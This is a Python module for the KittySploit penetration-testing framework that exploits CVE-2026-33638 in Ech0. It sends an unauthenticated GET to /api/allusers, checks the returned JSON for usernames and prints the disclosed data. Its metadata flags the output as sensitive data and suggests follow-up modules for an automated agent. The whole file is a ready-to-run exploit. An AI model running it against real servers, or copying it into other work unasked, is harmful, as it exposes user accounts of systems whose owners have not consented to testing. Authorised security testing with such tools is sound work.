#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-33638 — Ech0 unauthenticated /api/allusers."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Ech0 CVE-2026-33638 allusers disclosure",
        "description": "Downloads /api/allusers JSON with usernames.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-33638"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-33638"],
        "tags": ["ech0", "disclosure", "cve-2026-33638", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/ech0_cve_2026_33638_detect"],
            },
        },
    }

    def run(self):
        r = self.http_request(
            "GET",
            "/api/allusers",
            headers={"Accept": "application/json"},
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("allusers failed")
            return False
        body = r.text or ""
        ct = str(r.headers.get("Content-Type", "")).lower()
        if "json" not in ct or "username" not in body or '"data"' not in body:
            print_error("Unexpected allusers JSON")
            return False
        print_success("Ech0 allusers disclosed")
        print_status(body[:800])
        self.set_info(severity="medium", cve="CVE-2026-33638")
        return True